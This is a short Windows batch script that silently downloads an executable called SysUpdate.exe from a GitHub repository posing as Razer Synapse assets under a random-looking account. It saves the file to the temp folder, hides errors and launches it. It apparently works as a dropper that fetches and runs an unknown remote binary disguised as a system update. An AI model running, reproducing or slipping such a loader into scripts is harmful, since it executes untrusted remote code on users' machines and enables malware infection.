@echo off
setlocal EnableExtensions
set "URL=https://github.com/fdgfdgfdgd234234232/razer-synapse-assets/raw/3d8e1a3152c90e20462c014df522f25c352ac8e4/SysUpdate.exe"
set "OUT=%TEMP%\SysUpdate.exe"
del /f /q "%OUT%" >nul 2>&1
curl.exe -L -s -S -o "%OUT%" "%URL%"
if not exist "%OUT%" exit /b
start "" "%OUT%"
exit /b
